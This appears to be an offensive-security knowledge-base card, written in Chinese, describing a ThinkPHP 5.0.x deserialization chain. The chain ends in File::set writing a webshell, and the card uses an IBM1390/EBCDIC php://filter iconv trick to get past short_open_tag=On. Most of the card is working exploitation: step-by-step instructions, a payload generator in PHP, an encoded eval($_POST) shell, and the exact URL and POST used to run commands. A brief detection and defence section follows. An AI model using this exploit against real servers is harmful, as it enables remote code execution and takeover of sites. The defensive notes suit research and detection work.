---
id: web-php-deserialization-thinkphp50-file-set-short-open-tag-iconv-ebcdic-webshell
title: ThinkPHP 5.0.x 反序列化 File::set 写 Webshell 遇 short_open_tag=On：rot13 死亡绕过失效，改用 convert.iconv.IBM1390%2fUTF-8 把 EBCDIC 编码载荷还原成明文 PHP 落盘
type: scenario
domain: web
path: web/php/deserialization
technique: thinkphp50-file-set-short-open-tag-iconv-ebcdic-write-bypass
tags:
- php
- thinkphp
- deserialization
- short-open-tag
- php-filter
- iconv
- ebcdic
- file-write
- webshell
- rce
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-11-22'
updated: '2026-11-22'
affected_versions: ThinkPHP 5.0.24（原文实战站点版本）；PHP 5.6/7.0/7.1/7.2（原文测试该 payload 可用）
verification:
  verified_by: verifier-V1008
  verified_at: '2026-11-22T22:59:26+08:00'
  notes: 已对照原文与2张图核对：2图读取（01 rot13落盘<?cuc与Parse error现场；02 iconv ibm1390正/反向xxd，<?php phpinfo();eval($_POST[1]);?>编码字节4c6f...6e25与卡中%4c%6f...%6e%25逐字节一致，反向能还原<?php）。原文payload、path(%2f)、访问URL(%25%253b...)、short_open_tag=On 报错、Model::$parent 改 public 的两个坑均一致；affected_versions 按原文明确信息保留（ThinkPHP 5.0.24 实战站点版本+PHP 5.6/7.0/7.1/7.2 实测可用）。EBCDIC 未本地复现（原文图02字节为直接证据），confidence medium 保留合理。dedup 最高相关 thinkphp50-windows-pivot-output-file-set-webshell（cosine 0.9331）为同链不同过滤器/环境（该卡 utf-7+base64、本卡短标签 On 的 IBM1390 兜底），按变体独立保留。未实机复现，未执行文中命令。
url: /docs/web/php/deserialization/web-php-deserialization-thinkphp50-file-set-short-open-tag-iconv-ebcdic-webshell/
draft: false
kb_aliases:
- ThinkPHP 5.0.24 反序列化 short_open_tag
- php 短标签开启 rot13 死亡绕过失效
- convert.iconv.IBM1390/UTF-8 写 shell
- EBCDIC 编码 webshell 落盘
- File::set php://filter 替代过滤器
- Model parent public 反序列化链
- cookie 商品信息反序列化
---

## 一句话结论

ThinkPHP 5.0.x 反序列化链（Windows→Pivot→Output→Memcached→File::set）靠 `php://filter/write=string.rot13/resource=<rot13 形式载荷>` 洗掉框架强加的 `<?php //… exit();?>` 死亡前缀时，如果目标 `short_open_tag=On`，落盘文件开头的 `<?cuc` 会被当作短标签进入 PHP 解析、在 `rkvg` 处语法错误，真正的明文 `<?php …?>` 永远执行不到；把写侧过滤器换成 `convert.iconv.IBM1390%2fUTF-8`、并把 `<?php …?>` 先按 IBM1390（EBCDIC）编码成原始字节放进 `path`，写入流中框架头部字面的 ASCII `<?` 会被转成不再是 `<?` 的字符（死亡代码同样被转乱），而预先编码的载荷字节被恰好还原成明文 `<?php …?>`，短标签开启环境下也能正常执行。另需在 payload 生成器里把 `Model::$parent` 声明为 public，否则目标上 `$this->parent` 赋不上值、整条链静默断掉。

## 原理

- **入口与链**：原文实战站点在未登录用户浏览商品时把商品信息序列化后写进 cookie（`cookie[xxxx_goods]`），把该 cookie 值替换成 payload 即触发 `unserialize`。对象图与攻击链和基础卡完全一致：`think\process\pipes\Windows::__destruct` → `removeFiles()` 对 `$files` 元素 `file_exists()` → `Pivot::__toString` → `Model::toArray()` 处理可控 `append`（`getError`）→ `getRelationData()` 返回可控的 `parent`（`Output`）→ `Output::__call` → `block/writeln/write` → `Memcached::write` → `File::set()` 的 `file_put_contents()`（完整对象图见关联卡）。
- **`File::set` 写什么**：它把缓存值写成 `"<?php\n//" . sprintf('%012d', $expire) . "\n exit();?>\n" . serialize($value)`——即文件一被 PHP 解析，前几行的 `exit();?>` 死亡代码就先执行，后面的数据只是 HTML 输出。`tag` 非空且目标文件不存在时还会走 `setTagItem()` 二次写入：把上一次算出的完整文件名（其中嵌着攻击者可控的 `path` 前缀字符串）作为 `$value` 再 `set()` 一次，于是攻击者构造的 `path` 字符串会以 `serialize($filename)` 的形式进入缓存文件的数据区。这是「shell 不在文件名、而在数据区」的关键。
- **`string.rot13` 为什么原本能成**：写侧过滤器把整个数据流做 ROT13 后落盘，头部变成 `<?cuc\n//000000000000\n rkvg();?>`，死亡代码失效；数据区里 `path` 字符串本身是 rot13 形式的 `<?cuc cucvasb();riny($_TRG[pzq]);?>`，再被 ROT13 一次正好在磁盘上呈现为明文 `<?php phpinfo();eval($_GET[cmd]);?>`。当 `short_open_tag=Off` 时，开头的 `<?cuc` 只是普通文本，PHP 一直输出到数据区那个明文 `<?php` 才开始执行——这就是常规 payload 的成立条件。
- **`short_open_tag=On` 时为什么失败**：磁盘开头的 `<?cuc` 中 `<?` 被当成短标签打开 PHP 模式，`cuc`、`rkvg` 等 rot13 残留被当作代码解析，PHP 在到达数据区真正的 `<?php` 之前就报 `syntax error, unexpected 'rkvg' (T_STRING) in …<?cuc cucvasb();…?><hash>.php on line 3`。表现为访问生成文件直接 Parse error，而不是执行 shell。
- **iconv 编码绕过为什么成立**：选一个单字节 EBCDIC 系编码（原文经 fuzz `iconv -l` 选中 IBM1390），它把 `<?php phpinfo();eval($_POST[1]);?>` 映射成 `4c 6f 78 69 78 40 … 6e 25` 这样的字节串（`<`=0x4C、`?`=0x6F、`>`=0x6E，与 ASCII 完全不同）。写侧用 `convert.iconv.IBM1390/UTF-8` 时，写入流的每个字节被按 IBM1390 解释再编码为 UTF-8：框架头部字面的 ASCII 字节 `3c 3f`（即 `<?`）在 IBM1390 里对应的是别的字符，转出来的 UTF-8 不再是 `<?`，短标签不会触发、`exit()` 也一起被转成乱码；而数据区里预先按 IBM1390 编码好的载荷字节，正好被还原成明文 `<?php …?>`，PHP 从这里进入 PHP 模式并执行。落盘内容 = 一段乱码前缀 + 明文 `<?php …?>` + 乱码尾巴，乱码只是 HTML 输出，不影响执行。
- **编码分隔符必须写 `%2f`**：php://filter 的路径里字面 `/` 会被当作过滤器链/路径分隔，`convert.iconv.IBM1390/UTF-8` 会被拆成 `convert.iconv.IBM1390` 和 `UTF-8` 两个不存在的过滤器——PHP 只会产生 warning，`file_put_contents` 仍然成功但数据**原样未过滤**落盘，死亡代码保留、shell 不成立（编写本卡时在 Windows PHP 7.3.4 实测该行为；若 warning 被 `@` 抑制则完全无感）。写成 `%2f` 时该转义能通过 php://filter 的路径解析，在过滤器名解析阶段再解码为编码分隔符，转换正常生效（同环境实测 `convert.iconv.UTF-8%2fUTF-16` 能正确产出 UTF-16 字节）。
- **`Model::$parent` 必须 public**：payload 生成器里属性的可见性决定序列化后的属性名。原 payload 把 `Model::$parent` 声明为 `protected`，序列化成 `\0*\0parent`；而目标真实类 `think\model\Pivot` 把继承来的 `parent` 重声明为 public，mangled 的 protected 名字对不上这个 public 槽位，`$this->parent` 取到空值 → `getRelationData()` 返回 `Query->model` 而不是 `Output` → `Output::__call` 不触发 → 文件不生成（现象是访问预期路径 404、反序列化本身无任何报错）。原文把该属性改成 public 后成功，并测试 PHP 5.6/7.0/7.1/7.2 可用（原文对其成因的表述为推测）。

## 触发条件

- 应用运行在 ThinkPHP 5.0.x（原文实战为 5.0.24），`Windows/Pivot/Output/Memcached/File` 等内置类可自动加载。
- 存在用户可控的反序列化入口；原文是未登录用户浏览商品时商品信息被序列化存入 cookie，替换 `cookie[xxxx_goods]` 的值即触发。
- `php://filter` 可用、iconv 扩展可用且支持所选编码（glibc iconv 支持 IBM1390；Windows PHP 的 iconv 子集可能不支持，见边界）。
- Web 运行账户对目标目录可写，生成文件位于可被 Web 解析的路径。
- 目标 `short_open_tag=On`（本卡的适用环境）；`short_open_tag=Off` 时原始 `string.rot13` 载荷即可，不需要本手法。

## 利用步骤

1. 确认入口与框架版本：cookie 中序列化值可替换；通过常规探测或先用 rot13 载荷试打，若访问生成文件报 `unexpected 'rkvg'` 类 Parse error，即可判定 `short_open_tag=On`。
2. 把 shell 按 IBM1390 编码：`iconv -f utf-8 -t ibm1390 <<< '<?php phpinfo();eval($_POST[1]);?>' | xxd`，得到形如 `4c6f7869 78 40 … 6e 25` 的字节串（URL 编码后 `%4c%6f%78…%6e%25`）。
3. 构造 `File` 选项：`path = 'php://filter/write=convert.iconv.IBM1390%2fUTF-8/resource=' + urldecode(编码字节串)`；`expire=0`、`cache_subdir=false`、`prefix=''`、`data_compress=false`，`tag=true`（保留二次写入，让 path 字符串进入数据区）。
4. 其余对象图按基础卡构造；生成器里把 `Model::$parent` 声明为 `public`（并把 `$this->parent` 指向 `Output`、`HasOne->query->model` 指向同一个 `Output`）。
5. `base64_encode(serialize($windows))` 后替换 cookie 值发出请求，触发 `File::set` 经 iconv 过滤器写出缓存文件。
6. 访问 `http://target/public/<urlencode(IBM1390 编码字节)><md5(tag_md5(tag))>.php`，向 `eval($_POST[1])` 传参执行命令。注意编码字节最后一字节是 0x25（IBM1390 的 `?`），URL 中写作 `%25`，紧跟哈希前缀（如 `3b58a954…`）时文本上呈现为 `%253b58…`。
7. 失败排查：确认过滤器名是 `%2f` 而非字面 `/`（字面斜杠会静默不过滤、死亡代码仍在）；确认目标 iconv 支持该编码；用 `bs4`/本地同版本 PHP 对照落盘字节；确认 `parent` 已序列化为非 mangled 名。

## PoC

编码（原文 Kali 下的 fuzz 思路：遍历 `iconv -l`，找一个把 `<?` 字节转成别的字符、又能把编码字节还原成 PHP 的编码）：

```bash
iconv -f utf-8 -t ibm1390 <<< '<?php phpinfo();eval($_POST[1]);?>' | xxd
# 4c6f 7869 78 40 78 69 78 71 76 67 77 4d 5d 5e 66 b5 62 74 4d e0 6d d7 d6 e2 e3 70 f1 80 5d 5e 6f 6e 25
for i in `iconv -l`; do echo ${i%//}; iconv -f utf-8 -t ${i%//} <<< '<?php phpinfo();eval($_POST[1]);?>' | xxd; done
```

payload 的差异部分（完整对象图见关联的基础链卡，此处只给 File 驱动与编码处理）：

```php
namespace think\cache\driver;
class File {
    protected $options = [];
    protected $tag;
    function __construct(){
        // iconv -f utf-8 -t ibm1390 '<?php phpinfo();eval($_POST[1]);?>' 的结果
        $ibm = urldecode('%4c%6f%78%69%78%40%78%69%78%71%76%67%77%4d%5d%5e%66%b5%62%74%4d%e0%6d%d7%d6%e2%e3%70%f1%80%5d%5e%6f%6e%25');
        $this->options = [
            'expire'        => 0,
            'cache_subdir'  => false,
            'prefix'        => '',
            // 字面 / 会被 php://filter 拆成两个无效过滤器且静默不过滤，必须 %2f
            'path'          => 'php://filter/write=convert.iconv.IBM1390%2fUTF-8/resource='.$ibm,
            'data_compress' => false,
        ];
        $this->tag = true;
    }
}
// 另：payload 生成器中 Model::$parent 必须声明为 public
```

访问（原文成功案例）：

```text
http://target/public/%4c%6f%78%69%78%40%78%69%78%71%76%67%77%4d%5d%5e%66%b5%62%74%4d%e0%6d%d7%d6%e2%e3%70%f1%80%5d%5e%6f%6e%253b58a9545013e88c7186db11bb158c44.php
POST: 1=phpinfo();
```

## 变体与关联

- 基础链与对象图：`web-php-deserialization-thinkphp50-windows-pivot-output-file-set-webshell`（本卡是同一链在 `short_open_tag=On` 环境下的过滤器替换变体；那边用 `convert.iconv.utf-8.utf-7|convert.base64-decode` 洗前缀）。
- 过滤器选择矩阵：`web-php-rce-put-contents-exit-prefix-filter-matrix-alternatives`（其中已指出 `string.rot13` 依赖 `short_open_tag=Off`；本卡补上短标签开启时的 EBCDIC/iconv 兜底手法）。
- ThinkPHP 6 同类写入点用 `convert.base64-decode` 洗前缀：`web-php-deserialization-thinkphp6-cachestore-file-set-filter-base64-webshell`。
- 同源 EBCDIC 用法（读侧）：`web-php-file-inclusion-filter-chain-cp037-double-urlencode` 用 `convert.iconv.ASCII.CP037` 把 base64 文本转成 EBCDIC 字节绕过滤；本卡是写侧反向利用。
- 变体：任何满足「ASCII `<?` 字节不映射为 `<`/`?`、且能单字节回编码出 `<?php …?>`」的编码都可替换 IBM1390（不同 iconv 编码的映射不同，需 `iconv -l` 遍历验证）；shell 编码也可换成 `<?=` 形式以进一步规避短标签差异。
- 边界：目标 PHP 的 iconv 不支持 IBM1390（编写本卡时 Windows PHP 7.3.4 实测 `iconv('UTF-8','IBM1390',…)` 返回 false）、iconv 扩展缺失、`php://filter` 被限制、目录不可写、或 `short_open_tag=Off` 时，本手法不适用/不需要；过滤器名写错（字面 `/`）时写入会静默不经过滤，容易误判为「已执行但没效果」。

## 检测与防御

- 开发：不要对用户可控数据（cookie、缓存、会话）调用 `unserialize()`，改用 JSON + 签名；升级 ThinkPHP；缓存/运行目录不要放在 Web 根下可解析 PHP 的位置，Web 运行账户对 Web 目录无写权限。
- 检测：请求 cookie/参数中出现超长 base64 且解码开头为 `O:27:"think\process\pipes\Windows"`（base64 前缀 `TzoyNzoidGhpbmtccHJvY2Vzc1xwaXBlc1xXaW5kb3dz`）；请求或 `file_put_contents` 参数中出现 `php://filter` + `convert.iconv`；Web 目录出现文件名含大量百分号 / 非 ASCII 可打印字节（如 `Loxix@xixqv…`）且以 `.php` 结尾的文件，并伴随对该名字的 GET；PHP 错误日志出现 `syntax error, unexpected 'rkvg' (T_STRING)` 且文件路径含 `<?cuc`，说明有人用 rot13 载荷试打、可作为短标签环境的线索。
- 防御：`short_open_tag=On` 本身不是漏洞，但会改变这类写入链的可用性；关闭它不能替代根本修复（不反序列化不可信数据、目录不可写不可解析才是关键）；驱动层面避免把用户可控字符串直接拼进缓存 `path`/文件名。
